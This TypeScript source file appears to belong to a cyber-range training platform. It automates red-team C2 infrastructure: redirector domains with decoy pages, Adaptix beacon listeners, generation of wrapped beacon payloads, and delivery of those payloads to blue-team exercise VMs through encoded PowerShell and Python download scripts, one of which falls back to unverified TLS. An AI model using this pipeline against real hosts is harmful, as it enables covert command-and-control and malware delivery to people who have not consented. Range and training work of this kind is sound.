  const redirectorIp = await resolveVmIp(redirectorVm)
  if (!redirectorIp) {
    return failure("upstream", "Could not determine the redirector VM IP address. Refresh the slot VM mapping first.")
  }
  let kaliIp: string | null = null
  if (mode === "https-terminate") {
    kaliIp = kali ? await resolveVmIp(kali) : null
    if (!kaliIp) {
      return failure("upstream", "Could not determine the Kali/Adaptix VM IP address. Refresh the slot VM mapping first.")
    }
  }

  const hollownet = await ensureHollownetDnsAndCert(inetVm, domain, redirectorIp)
  if (!hollownet.ok) return hollownet

  const decoyTitleRaw = typeof input.decoyTitle === "string" ? input.decoyTitle.trim().slice(0, 140) : ""
  const decoyHeadlineRaw = typeof input.decoyHeadline === "string" ? input.decoyHeadline.trim().slice(0, 220) : ""
  const decoyBodyRaw = typeof input.decoyBody === "string" ? input.decoyBody.trim().slice(0, 8000) : ""
  const decoy = {
    title: decoyTitleRaw || domain,
    headline: decoyHeadlineRaw || decoyTitleRaw || domain,
    body: decoyBodyRaw || "Nothing to see here.",
  }

  const stateEntry: Record<string, unknown> = {
    domain,
    mode,
    tls_cert_pem: hollownet.certPem,
    tls_key_pem: hollownet.keyPem,
    decoy,
  }
  if (mode === "redirect") {
    stateEntry.redirect_url = redirectUrl
  } else {
    stateEntry.upstream_scheme = "https"
    stateEntry.upstream_host = kaliIp
    stateEntry.upstream_port = listenerPort
    stateEntry.allowed_paths = allowedPaths
  }

  const applied = await applyRedirectorDomain(redirectorVm, stateEntry)
  if (!applied.ok) {
    await restoreHollownetDns(inetVm, domain, hollownet.previousDns)
    return applied
  }

  let listener: AdaptixListenerSummary | null = null
  if (wantsListener && kali) {
    const rawAgents = Array.isArray(input.userAgents)
      ? input.userAgents
      : typeof input.userAgents === "string"
        ? input.userAgents.split(/\r?\n/)
        : []
    const userAgents = rawAgents
      .map((ua) => (typeof ua === "string" ? ua.trim() : ""))
      .filter(Boolean)
      .slice(0, 8)
    const encryptKey = randomBytes(16).toString("hex")
    const built = buildBeaconHttpListenerConfig({
      domain,
      listenerPort,
      allowedPaths,
      encryptKey,
      userAgents,
    })
    if (!built.ok) {
      if (!applied.replaced) await removeRedirectorDomain(redirectorVm, domain)
      await restoreHollownetDns(inetVm, domain, hollownet.previousDns)
      return failure("invalid", built.error)
    }
    const created = await createAndVerifyBeaconListener(kali, {
      name: listenerName,
      port: listenerPort,
      domain,
      builtConfig: built.config,
    })
    if (!created.ok) {
      if (!applied.replaced) await removeRedirectorDomain(redirectorVm, domain)
      await restoreHollownetDns(inetVm, domain, hollownet.previousDns)
      return created
    }
    listener = created.listener
  }

  return {
    ok: true,
    domain,
    mode,
    httpsBase: `https://${domain}`,
    listener,
    redirector: {
      replaced: applied.replaced,
      changed: applied.changed,
      reloaded: applied.reloaded,
      nginxActive: applied.nginxActive,
    },
  }
}

export async function removeRedirector(
  slot: ExerciseSlot,
  input: { domain?: unknown },
): Promise<RedInfraResult<{ domain: string; removed: boolean; dnsUnpinned: boolean }>> {
  const domainRes = validateDomainInput(input.domain)
  if (!domainRes.ok) return failure("invalid", domainRes.error)
  const domain = domainRes.domain
  const vms = listExerciseVms(slot.exerciseId, slot.id)
  const redirectorVm = findRedirectorVm(vms)
  if (!redirectorVm) {
    return failure(
      "not_found",
      "No redirector VM is mapped in this slot. Deploy the training blueprint (cdn01 on VLAN 50) and sync VMs.",
    )
  }
  const removed = await removeRedirectorDomain(redirectorVm, domain)
  if (!removed.ok) return removed
  const inetVm = findFakeInternetVm(vms)
  const dnsUnpinned = inetVm ? await restoreHollownetDns(inetVm, domain, null) : false
  return { ok: true, domain, removed: removed.removed, dnsUnpinned }
}

async function createAndVerifyBeaconListener(
  kali: ExerciseVm,
  input: { name: string; port: number; domain: string; builtConfig: Record<string, unknown> },
): Promise<RedInfraResult<{ listener: AdaptixListenerSummary }>> {
  const pre = await adaptixInspect(kali)
  if (!pre.reachable) {
    return failure("upstream", pre.error || "Adaptix teamserver is unreachable on kali01.")
  }
  const existing = pre.listeners.find((l) => l.name === input.name)
  if (existing) {
    const stopped = await adaptixStopListener(kali, {
      name: existing.name,
      type: existing.regName || "BeaconHTTP",
    })
    if (!stopped.ok) return failure("upstream", stopped.error || "Could not stop the existing redirector listener.")
  }
  const created = await adaptixCreateListener(kali, {
    name: input.name,
    type: "BeaconHTTP",
    config: input.builtConfig,
  })
  if (!created.ok) return failure("upstream", created.error || "Adaptix listener create failed.")
  const after = await adaptixInspect(kali)
  if (!after.reachable) {
    return failure("upstream", after.error || "Could not verify the Adaptix listener after creation.")
  }
  const listener = after.listeners.find((l) => l.name === input.name)
  if (!listener || listener.status !== "Listen") {
    if (listener) {
      await adaptixStopListener(kali, { name: listener.name, type: listener.regName || "BeaconHTTP" })
    }
    return failure(
      "upstream",
      `Adaptix did not start listener ${input.name}${listener?.status ? ` (status ${listener.status})` : ""}. Check the bind port and Adaptix logs on kali01.`,
    )
  }
  return { ok: true, listener }
}

export async function createAdaptixListener(
  slot: ExerciseSlot,
  input: {
    domain?: unknown
    listenerName?: unknown
    listenerPort?: unknown
    allowedPaths?: unknown
    userAgents?: unknown
  },
): Promise<RedInfraResult<{ listener: AdaptixListenerSummary }>> {
  const domainRes = validateDomainInput(input.domain)
  if (!domainRes.ok) return failure("invalid", domainRes.error)
  const listenerName = typeof input.listenerName === "string" ? input.listenerName.trim() : ""
  if (!isValidListenerName(listenerName)) {
    return failure("invalid", "Listener name must be 1-64 characters using letters, digits, underscore, or hyphen.")
  }
  const portRes = validateListenerPort(input.listenerPort)
  if (!portRes.ok) return failure("invalid", portRes.error)
  const pathsRes = parseAllowedPathsInput(input.allowedPaths)
  if (!pathsRes.ok) return failure("invalid", pathsRes.error)

  const rawAgents = Array.isArray(input.userAgents)
    ? input.userAgents
    : typeof input.userAgents === "string"
      ? input.userAgents.split(/\r?\n/)
      : []
  const userAgents = rawAgents
    .map((ua) => (typeof ua === "string" ? ua.trim() : ""))
    .filter(Boolean)
    .slice(0, 8)
  const built = buildBeaconHttpListenerConfig({
    domain: domainRes.domain,
    listenerPort: portRes.port,
    allowedPaths: pathsRes.paths,
    encryptKey: randomBytes(16).toString("hex"),
    userAgents,
  })
  if (!built.ok) return failure("invalid", built.error)

  const vm = findAdaptixKaliVm(listExerciseVms(slot.exerciseId, slot.id))
  if (!vm) return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  const preflight = await adaptixInspect(vm)
  if (!preflight.reachable) {
    return failure("upstream", preflight.error || "Adaptix teamserver is unreachable on kali01.")
  }
  const portConflict = preflight.listeners.find(
    (l) => l.name !== listenerName && Number(l.bindPort) === portRes.port,
  )
  if (portConflict) {
    return failure(
      "conflict",
      `Port ${portRes.port} is already used by Adaptix listener ${portConflict.name}. Choose another port.`,
    )
  }
  return createAndVerifyBeaconListener(vm, {
    name: listenerName,
    port: portRes.port,
    domain: domainRes.domain,
    builtConfig: built.config,
  })
}

export async function stopAdaptixListener(
  slot: ExerciseSlot,
  input: { listenerName?: unknown },
): Promise<RedInfraResult<{ stopped: string }>> {
  const name = typeof input.listenerName === "string" ? input.listenerName.trim() : ""
  if (!isValidListenerName(name)) return failure("invalid", "Invalid listener name.")
  const vm = findAdaptixKaliVm(listExerciseVms(slot.exerciseId, slot.id))
  if (!vm) return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  const snapshot = await adaptixInspect(vm)
  if (!snapshot.reachable) {
    return failure("upstream", snapshot.error || "Adaptix teamserver is unreachable on kali01.")
  }
  const existing = snapshot.listeners.find((l) => l.name === name)
  if (!existing) return failure("not_found", `Adaptix listener ${name} was not found on kali01.`)
  const stopped = await adaptixStopListener(vm, {
    name,
    type: existing.regName || "BeaconHTTP",
  })
  if (!stopped.ok) return failure("upstream", stopped.error || "Adaptix listener stop failed.")
  return { ok: true, stopped: name }
}

export async function generateReflectraPayload(
  slot: ExerciseSlot,
  input: {
    listenerName?: unknown
    sleepSeconds?: unknown
    jitter?: unknown
    userAgent?: unknown
  },
): Promise<RedInfraResult<{ artifact: PayloadArtifactManifest }>> {
  const listenerName = typeof input.listenerName === "string" ? input.listenerName.trim() : ""
  if (!isValidListenerName(listenerName)) {
    return failure("invalid", "Choose an active Adaptix listener before generating a payload.")
  }
  const built = buildAdaptixAgentGenerateConfig({
    sleepSeconds: input.sleepSeconds as number | string | undefined,
    jitter: input.jitter as number | string | undefined,
    userAgent: typeof input.userAgent === "string" ? input.userAgent : undefined,
  })
  if (!built.ok) return failure("invalid", built.error)

  const vm = findAdaptixKaliVm(listExerciseVms(slot.exerciseId, slot.id))
  if (!vm) return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  const snapshot = await adaptixInspect(vm)
  if (!snapshot.reachable) {
    return failure("upstream", snapshot.error || "Adaptix teamserver is unreachable on kali01.")
  }
  const listener = snapshot.listeners.find((l) => l.name === listenerName)
  if (!listener) return failure("invalid", `Adaptix listener ${listenerName} was not found.`)
  if (listener.regName && listener.regName !== "BeaconHTTP") {
    return failure("invalid", "Only BeaconHTTP listeners can generate Reflectra-wrapped payloads.")
  }
  if (listener.status !== "Listen") {
    return failure(
      "invalid",
      `Listener ${listenerName} is not running (status ${listener.status || "unknown"}). Start it before generating a payload.`,
    )
  }

  let domain: string | null = null
  const callback = listener.callbackAddresses[0] || listener.hostHeader[0] || ""
  if (callback) {
    const hostPart = callback.split(":")[0] ?? ""
    const parsed = validateDomainInput(hostPart)
    if (parsed.ok) domain = parsed.domain
  }

  const artifactId = `pl-${Date.now().toString(36)}-${randomBytes(4).toString("hex")}`
  const generated = await adaptixGenerateReflectraPayload(vm, {
    slotId: slot.id,
    artifactId,
    listenerName,
    domain,
    agentConfig: built.config,
  })
  if (!generated.ok || !generated.artifact) {
    return failure("upstream", generated.error || "Adaptix payload generation failed.")
  }
  return { ok: true, artifact: generated.artifact }
}

export async function downloadPayloadArtifact(
  slot: ExerciseSlot,
  input: { artifactId?: unknown; fileName?: unknown },
): Promise<RedInfraResult<{ fileName: string; buffer: Buffer; sha256: string }>> {
  const artifactId = typeof input.artifactId === "string" ? input.artifactId.trim() : ""
  const fileName = typeof input.fileName === "string" ? input.fileName.trim() : ""
  if (!isValidArtifactId(artifactId) || !isValidArtifactFileName(fileName)) {
    return failure("invalid", "Invalid artifact id or file name.")
  }
  const vm = findAdaptixKaliVm(listExerciseVms(slot.exerciseId, slot.id))
  if (!vm) return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  const manifestRes = await loadPayloadManifest(vm, slot.id, artifactId)
  if (!manifestRes.ok) return manifestRes
  const entry = manifestRes.manifest.files.find((file) => file.name === fileName)
  if (!entry) return failure("not_found", "That file is not part of this payload artifact.")
  if (entry.size > MAX_ARTIFACT_FILE_BYTES) {
    return failure("invalid", "Artifact file is too large to download through LUX.")
  }
  const chunks: Buffer[] = []
  const hash = createHash("sha256")
  let total = 0
  while (total < entry.size) {
    const length = Math.min(ARTIFACT_CHUNK_SIZE, entry.size - total)
    const chunk = await readKaliArtifactChunk(vm, slot.id, artifactId, fileName, total, length)
    if (!chunk.ok) return chunk
    if (chunk.data.length !== length) {
      return failure("upstream", "Artifact read from kali01 returned an unexpected number of bytes.")
    }
    chunks.push(chunk.data)
    hash.update(chunk.data)
    total += chunk.data.length
  }
  const digest = hash.digest("hex")
  if (digest !== entry.sha256) {
    return failure("upstream", "Artifact file failed its SHA256 integrity check.")
  }
  return { ok: true, fileName: entry.name, buffer: Buffer.concat(chunks), sha256: digest }
}

const REDIRECTOR_BEGIN_SCRIPT = [
  "import json, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "name = cfg['fileName']",
  "if not name or '/' in name or chr(92) in name or '..' in name or name.startswith('.'):",
  "  print(json.dumps({'ok': False, 'error': 'Invalid artifact file name.'}))",
  "  sys.exit(0)",
  "artifacts = pathlib.Path(" + JSON.stringify(REDIRECTOR_ARTIFACTS_DIR) + ")",
  "artifacts.mkdir(parents=True, exist_ok=True)",
  "part = artifacts / (name + '.luxpart')",
  "try:",
  "  if part.exists():",
  "    part.unlink()",
  "  part.touch()",
  "except OSError as e:",
  "  print(json.dumps({'ok': False, 'error': 'Could not stage artifact on redirector: ' + str(e)[:200]}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True}))",
].join("\n")

const REDIRECTOR_WRITE_CHUNK_SCRIPT = [
  "import base64, json, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "name = cfg['fileName']",
  "if not name or '/' in name or chr(92) in name or '..' in name or name.startswith('.'):",
  "  print(json.dumps({'ok': False, 'error': 'Invalid artifact file name.'}))",
  "  sys.exit(0)",
  "part = pathlib.Path(" + JSON.stringify(REDIRECTOR_ARTIFACTS_DIR) + ") / (name + '.luxpart')",
  "if not part.is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Staged artifact upload is missing on the redirector.'}))",
  "  sys.exit(0)",
  "try:",
  "  data = base64.b64decode(cfg.get('data') or '')",
  "  offset = max(0, int(cfg.get('offset') or 0))",
  "  with part.open('r+b') as f:",
  "    f.seek(offset)",
  "    f.write(data)",
  "except Exception as e:",
  "  print(json.dumps({'ok': False, 'error': 'Could not write artifact chunk on redirector: ' + str(e)[:200]}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True, 'offset': offset, 'written': len(data)}))",
].join("\n")

const REDIRECTOR_FINALIZE_SCRIPT = [
  "import hashlib, json, os, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "name = cfg['fileName']",
  "if not name or '/' in name or chr(92) in name or '..' in name or name.startswith('.'):",
  "  print(json.dumps({'ok': False, 'error': 'Invalid artifact file name.'}))",
  "  sys.exit(0)",
  "artifacts = pathlib.Path(" + JSON.stringify(REDIRECTOR_ARTIFACTS_DIR) + ")",
  "part = artifacts / (name + '.luxpart')",
  "final_path = artifacts / name",
  "if not part.is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Staged artifact upload is missing on the redirector.'}))",
  "  sys.exit(0)",
  "h = hashlib.sha256()",
  "size = 0",
  "with part.open('rb') as f:",
  "  for chunk in iter(lambda: f.read(1024 * 1024), b''):",
  "    h.update(chunk)",
  "    size += len(chunk)",
  "digest = h.hexdigest()",
  "expected_size = int(cfg['expectedSize'])",
  "expected_sha = str(cfg['expectedSha256']).lower()",
  "if size != expected_size or digest != expected_sha:",
  "  try:",
  "    part.unlink()",
  "  except OSError:",
  "    pass",
  "  print(json.dumps({'ok': False, 'error': 'Uploaded artifact failed integrity check (size ' + str(size) + ', sha256 ' + digest + ').'}))",
  "  sys.exit(0)",
  "os.chmod(part, 0o644)",
  "os.replace(part, final_path)",
  "print(json.dumps({'ok': True, 'name': name, 'size': size, 'sha256': digest}))",
].join("\n")

const REDIRECTOR_CLEANUP_SCRIPT = [
  "import json, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "name = cfg['fileName']",
  "if name and '/' not in name and chr(92) not in name and '..' not in name:",
  "  part = pathlib.Path(" + JSON.stringify(REDIRECTOR_ARTIFACTS_DIR) + ") / (name + '.luxpart')",
  "  try:",
  "    part.unlink(missing_ok=True)",
  "  except OSError:",
  "    pass",
  "print(json.dumps({'ok': True}))",
].join("\n")

async function cleanupRedirectorTemp(vm: ExerciseVm, fileName: string): Promise<void> {
  await execGuestPythonJson(vm.proxmoxId, REDIRECTOR_CLEANUP_SCRIPT, { fileName }, { timeoutMs: 10_000 })
}

export async function publishPayloadArtifact(
  slot: ExerciseSlot,
  input: { artifactId?: unknown; fileName?: unknown },
): Promise<
  RedInfraResult<{
    artifactId: string
    sourceFileName: string
    publishName: string
    size: number
    sha256: string
    urlPath: string
  }>
> {
  const artifactId = typeof input.artifactId === "string" ? input.artifactId.trim() : ""
  const fileName = typeof input.fileName === "string" ? input.fileName.trim() : ""
  if (!isValidArtifactId(artifactId) || !isValidArtifactFileName(fileName)) {
    return failure("invalid", "Invalid artifact id or file name.")
  }
  const vms = listExerciseVms(slot.exerciseId, slot.id)
  const kali = findAdaptixKaliVm(vms)
  if (!kali) return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  const redirectorVm = findRedirectorVm(vms)
  if (!redirectorVm) {
    return failure(
      "not_found",
      "No redirector VM is mapped in this slot. Deploy the training blueprint (cdn01 on VLAN 50) and sync VMs.",
    )
  }
  const manifestRes = await loadPayloadManifest(kali, slot.id, artifactId)
  if (!manifestRes.ok) return manifestRes
  const entry = manifestRes.manifest.files.find((file) => file.name === fileName)
  if (!entry) return failure("not_found", "That file is not part of this payload artifact.")
  if (entry.size > MAX_ARTIFACT_FILE_BYTES) {
    return failure("invalid", "Artifact file is too large to publish through LUX.")
  }
  const publishName = publishNameForArtifact(artifactId, entry.name)
  if (!isValidArtifactFileName(publishName)) {
    return failure("invalid", "Unable to derive a safe redirector file name for this artifact.")
  }

  const begin = await execGuestPythonJson(
    redirectorVm.proxmoxId,
    REDIRECTOR_BEGIN_SCRIPT,
    { fileName: publishName },
    { timeoutMs: 15_000 },
  )
  if (!begin.ok) return failure("upstream", begin.error || "Could not stage artifact on redirector.")

  let offset = 0
  while (offset < entry.size) {
    const length = Math.min(ARTIFACT_CHUNK_SIZE, entry.size - offset)
    const chunk = await readKaliArtifactChunk(kali, slot.id, artifactId, entry.name, offset, length)
    if (!chunk.ok) {
      await cleanupRedirectorTemp(redirectorVm, publishName)
      return chunk
    }
    if (chunk.data.length === 0) {
      await cleanupRedirectorTemp(redirectorVm, publishName)
      return failure("upstream", "Kali01 returned an empty artifact chunk.")
    }
    for (let sent = 0; sent < chunk.data.length; sent += ARTIFACT_WRITE_CHUNK_SIZE) {
      const part = chunk.data.subarray(sent, sent + ARTIFACT_WRITE_CHUNK_SIZE)
      const written = await execGuestPythonJson<{ written?: unknown }>(
        redirectorVm.proxmoxId,
        REDIRECTOR_WRITE_CHUNK_SCRIPT,
        { fileName: publishName, offset: offset + sent, data: part.toString("base64") },
        { timeoutMs: 20_000 },
      )
      if (!written.ok) {
        await cleanupRedirectorTemp(redirectorVm, publishName)
        return failure("upstream", written.error || "Could not write artifact chunk to redirector.")
      }
    }
    offset += chunk.data.length
  }

  const finalized = await execGuestPythonJson<{ size?: unknown; sha256?: unknown }>(
    redirectorVm.proxmoxId,
    REDIRECTOR_FINALIZE_SCRIPT,
    { fileName: publishName, expectedSize: entry.size, expectedSha256: entry.sha256 },
    { timeoutMs: 25_000 },
  )
  if (!finalized.ok) {
    await cleanupRedirectorTemp(redirectorVm, publishName)
    return failure("upstream", finalized.error || "Could not finalize artifact on redirector.")
  }
  const finalSize = Number(finalized.data?.size)
  const finalSha = typeof finalized.data?.sha256 === "string" ? finalized.data.sha256.toLowerCase() : ""
  if (finalSize !== entry.size || finalSha !== entry.sha256) {
    await cleanupRedirectorTemp(redirectorVm, publishName)
    return failure("upstream", "Redirector artifact failed integrity verification.")
  }
  return {
    ok: true,
    artifactId,
    sourceFileName: entry.name,
    publishName,
    size: entry.size,
    sha256: entry.sha256,
    urlPath: `/_dl/${publishName}`,
  }
}

function parseLastJsonLine(text: string): Record<string, unknown> | null {
  const lines = text
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean)
  for (let i = lines.length - 1; i >= 0; i -= 1) {
    try {
      const parsed = JSON.parse(lines[i]!) as unknown
      if (parsed && typeof parsed === "object") return parsed as Record<string, unknown>
    } catch {
      // keep scanning earlier lines
    }
  }
  return null
}

const WINDOWS_DELIVERY_TEMPLATE = (url: string, dest: string, sha256: string) => [
  "$ErrorActionPreference = 'Stop'",
  "try {",
  "  [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12",
  `  $url = '${url}'`,
  `  $dest = '${dest}'`,
  "  New-Item -ItemType Directory -Force -Path (Split-Path -Parent $dest) | Out-Null",
  "  if (Test-Path -LiteralPath $dest) { Remove-Item -LiteralPath $dest -Force }",
  "  $sw = [Diagnostics.Stopwatch]::StartNew()",
  "  Invoke-WebRequest -Uri $url -OutFile $dest -UseBasicParsing -TimeoutSec 120",
  "  $sw.Stop()",
  `  $expected = '${sha256}'`,
  "  $hash = (Get-FileHash -Algorithm SHA256 -LiteralPath $dest).Hash.ToLowerInvariant()",
  "  if ($hash -ne $expected) { Remove-Item -LiteralPath $dest -Force -ErrorAction SilentlyContinue; throw \"SHA256 mismatch: $hash\" }",
  "  $size = (Get-Item -LiteralPath $dest).Length",
  "  [pscustomobject]@{ ok = $true; path = $dest; sha256 = $hash; size = [int64]$size; durationMs = [int64]$sw.ElapsedMilliseconds } | ConvertTo-Json -Compress",
  "} catch {",
  "  $msg = $_.Exception.Message",
  "  [pscustomobject]@{ ok = $false; error = $msg } | ConvertTo-Json -Compress",
  "}",
].join("; ")

const LINUX_DELIVERY_SCRIPT = [
  "import hashlib, json, os, pathlib, ssl, sys, time, urllib.request, urllib.error",
  "cfg = json.loads(sys.stdin.read())",
  "def fail(msg):",
  "  print(json.dumps({'ok': False, 'error': msg[:400]}))",
  "  sys.exit(0)",
  "started = time.time()",
  "url = cfg['url']",
  "fname = cfg['fileName']",
  "dest_dir = pathlib.Path(cfg.get('destDir') or '/tmp')",
  "dest = dest_dir / fname",
  "part = dest_dir / (fname + '.luxpart')",
  "max_bytes = int(cfg.get('maxBytes') or 67108864)",
  "def fetch(ctx):",
  "  req = urllib.request.Request(url, headers={'User-Agent': 'lux-payload-delivery/1.0'})",
  "  total = 0",
  "  with urllib.request.urlopen(req, timeout=60, context=ctx) as resp, part.open('wb') as f:",
  "    while True:",
  "      chunk = resp.read(65536)",
  "      if not chunk:",
  "        break",
  "      total += len(chunk)",
  "      if total > max_bytes:",
  "        raise RuntimeError('download too large')",
  "      f.write(chunk)",
  "  return total",
  "tls_verified = True",
  "try:",
  "  total = fetch(ssl.create_default_context())",
  "except Exception as e:",
  "  msg = str(e)",
  "  if 'CERTIFICATE_VERIFY_FAILED' in msg or 'certificate verify failed' in msg.lower():",
  "    tls_verified = False",
  "    try:",
  "      total = fetch(ssl._create_unverified_context())",
  "    except Exception as e2:",
  "      try:",
  "        part.unlink(missing_ok=True)",
  "      except OSError:",
  "        pass",
  "      fail('Download failed even without TLS verification: ' + str(e2))",
  "  else:",
  "    try:",
  "      part.unlink(missing_ok=True)",
  "    except OSError:",
  "      pass",
  "    fail('Download failed: ' + msg)",
  "if not part.is_file():",
  "  fail('Download did not create a file.')",
  "h = hashlib.sha256()",
  "with part.open('rb') as f:",
  "  for chunk in iter(lambda: f.read(1024 * 1024), b''):",
  "    h.update(chunk)",
  "digest = h.hexdigest()",
  "if total != int(cfg['expectedSize']):",
  "  part.unlink(missing_ok=True)",
  "  fail('Downloaded size mismatch: got ' + str(total) + ' bytes, expected ' + str(cfg['expectedSize']))",
  "if digest != str(cfg['expectedSha256']).lower():",
  "  part.unlink(missing_ok=True)",
  "  fail('Downloaded SHA256 mismatch: got ' + digest)",
  "os.chmod(part, 0o644)",
  "os.replace(part, dest)",
  "print(json.dumps({'ok': True, 'path': str(dest), 'size': total, 'sha256': digest, 'tlsVerified': tls_verified, 'durationMs': int((time.time() - started) * 1000)}))",
].join("\n")

type DeliveryInput = {
  targetProxmoxId?: unknown
  artifactId?: unknown
  fileName?: unknown
  domain?: unknown
}

async function resolveDelivery(slot: ExerciseSlot, input: DeliveryInput) {
  const targetId = Number(input.targetProxmoxId)
  if (!Number.isInteger(targetId) || targetId <= 0) {
    return failure("invalid", "Select a blue-team target VM for delivery.")
  }
  const artifactId = typeof input.artifactId === "string" ? input.artifactId.trim() : ""
  const fileName = typeof input.fileName === "string" ? input.fileName.trim() : ""
  if (!isValidArtifactId(artifactId) || !isValidArtifactFileName(fileName)) {
    return failure("invalid", "Invalid artifact id or file name.")
  }
  const vms = listExerciseVms(slot.exerciseId, slot.id)
  const target = vms.find((vm) => vm.proxmoxId === targetId)
  if (!target || target.cell !== "blue") {
    return failure("not_found", "Target VM was not found among this slot's blue-team exercise boxes.")
  }
  if (!canReceiveDelivery(target)) {
    return failure("invalid", `${target.name} is a defender host. Deliveries cannot target it.`)
  }
  const kali = findAdaptixKaliVm(vms)
  if (!kali) return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  const redirectorVm = findRedirectorVm(vms)
  if (!redirectorVm) {
    return failure(
      "not_found",
      "No redirector VM is mapped in this slot. Deploy the training blueprint (cdn01 on VLAN 50) and sync VMs.",
    )
  }

  const manifestRes = await loadPayloadManifest(kali, slot.id, artifactId)
  if (!manifestRes.ok) return manifestRes
  const entry = manifestRes.manifest.files.find((file) => file.name === fileName)
  if (!entry) return failure("not_found", "That file is not part of this payload artifact.")
  const publishName = publishNameForArtifact(artifactId, entry.name)
  if (!isValidArtifactFileName(publishName)) {
    return failure("invalid", "Unable to derive a safe redirector file name for this artifact.")
  }

  const status = await inspectRedirector(redirectorVm)
  if (!status.reachable) return failure("upstream", status.error || "Redirector VM is unreachable.")
  const published = status.artifacts.find((item) => item.name === publishName && item.size === entry.size)
  if (!published) {
    return failure(
      "not_published",
      "This artifact file is not published on the redirector yet. Publish it before delivering to a box.",
    )
  }

  let domain = ""
  if (input.domain !== undefined && input.domain !== null && String(input.domain).trim()) {
    const domRes = validateDomainInput(input.domain)
    if (!domRes.ok) return failure("invalid", domRes.error)
    const entryFound = status.domains.find((d) => d.domain === domRes.domain && d.mode === "https-terminate")
    if (!entryFound) {
      return failure("invalid", `Domain ${domRes.domain} is not configured as an https-terminate redirector in this slot.`)
    }
    domain = entryFound.domain
  } else {
    const first = status.domains.find((d) => d.mode === "https-terminate")
    if (!first) {
      return failure("invalid", "Configure an https-terminate redirector domain before delivering a payload.")
    }
    domain = first.domain
  }

  const dest = target.os === "windows" ? `C:\\Users\\Public\\Downloads\\${entry.name}` : `/tmp/${entry.name}`
  return { ok: true as const, target, artifactId, entry, publishName, domain, dest }
}

/** Check a delivery and describe it, without touching the target. */
export async function planPayloadDelivery(
  slot: ExerciseSlot,
  input: DeliveryInput,
): Promise<RedInfraResult<{ target: ExerciseVm; artifactId: string; fileName: string; domain: string; path: string }>> {
  const plan = await resolveDelivery(slot, input)
  if (!plan.ok) return plan
  return { ok: true, target: plan.target, artifactId: plan.artifactId, fileName: plan.entry.name, domain: plan.domain, path: plan.dest }
}

export async function deliverPayloadToTarget(
  slot: ExerciseSlot,
  input: DeliveryInput,
): Promise<
  RedInfraResult<{
    target: { proxmoxId: number; name: string; os: ExerciseVmOs; zone: ExerciseVmZone }
    url: string
    fileName: string
    publishName: string
    path: string
    size: number
    sha256: string
    tlsVerified: boolean
    durationMs: number
  }>
> {
  const plan = await resolveDelivery(slot, input)
  if (!plan.ok) return plan
  const { target, entry, publishName, domain, dest } = plan

  const url = `https://${domain}/_dl/${publishName}`
  const started = Date.now()

  if (target.os === "windows") {
    const ps = WINDOWS_DELIVERY_TEMPLATE(url, dest, entry.sha256)
    const encoded = Buffer.from(ps, "utf16le").toString("base64")
    try {
      const creds = resolveExerciseProxmoxCredentials()
      const res = await proxmoxGuestExec(
        creds,
        target.proxmoxId,
        ["powershell.exe", "-NoProfile", "-NonInteractive", "-EncodedCommand", encoded],
        { timeoutMs: 140_000 },
      )
      if (!res.ok) {
        return failure("upstream", res.error || res.stderr || "Guest agent could not run the Windows delivery command.")
      }
      const parsed = parseLastJsonLine(res.stdout)
      if (!parsed || parsed.ok !== true) {
        const detail =
          parsed && typeof parsed.error === "string"
            ? parsed.error
            : (res.stderr || res.stdout || "Windows delivery command failed.").trim().slice(-300)
        return failure("upstream", `Payload download on ${target.name} failed: ${detail}`)
      }
      const reportedSha = typeof parsed.sha256 === "string" ? parsed.sha256.toLowerCase() : ""
      if (reportedSha !== entry.sha256) {
        return failure("upstream", `Delivered file on ${target.name} failed its SHA256 verification.`)
      }
      return {
        ok: true,
        target: { proxmoxId: target.proxmoxId, name: target.name, os: target.os, zone: target.zone },
        url,
        fileName: entry.name,
        publishName,
        path: typeof parsed.path === "string" ? parsed.path : dest,
        size: entry.size,
        sha256: entry.sha256,
        tlsVerified: true,
        durationMs: Date.now() - started,
      }
    } catch (err) {
      return failure("upstream", err instanceof Error ? err.message : String(err))
    }
  }

  const res = await execGuestPythonJson<{
    path?: unknown
    size?: unknown
    sha256?: unknown
    tlsVerified?: unknown
    durationMs?: unknown
  }>(
    target.proxmoxId,
    LINUX_DELIVERY_SCRIPT,
    {
      url,
      fileName: entry.name,
      destDir: "/tmp",
      expectedSha256: entry.sha256,
      expectedSize: entry.size,
      maxBytes: MAX_ARTIFACT_FILE_BYTES,
    },
    { timeoutMs: 140_000 },
  )
  if (!res.ok) {
    return failure("upstream", res.error || `Payload download on ${target.name} failed.`)
  }
  const reportedSha = typeof res.data?.sha256 === "string" ? res.data.sha256.toLowerCase() : ""
  if (reportedSha !== entry.sha256) {
    return failure("upstream", `Delivered file on ${target.name} failed its SHA256 verification.`)
  }
  return {
    ok: true,
    target: { proxmoxId: target.proxmoxId, name: target.name, os: target.os, zone: target.zone },
    url,
    fileName: entry.name,
    publishName,
    path: typeof res.data?.path === "string" ? res.data.path : `/tmp/${entry.name}`,
    size: entry.size,
    sha256: entry.sha256,
    tlsVerified: res.data?.tlsVerified === true,
    durationMs: Number.isFinite(Number(res.data?.durationMs))
      ? Math.max(0, Math.round(Number(res.data?.durationMs)))
      : Date.now() - started,
  }
}
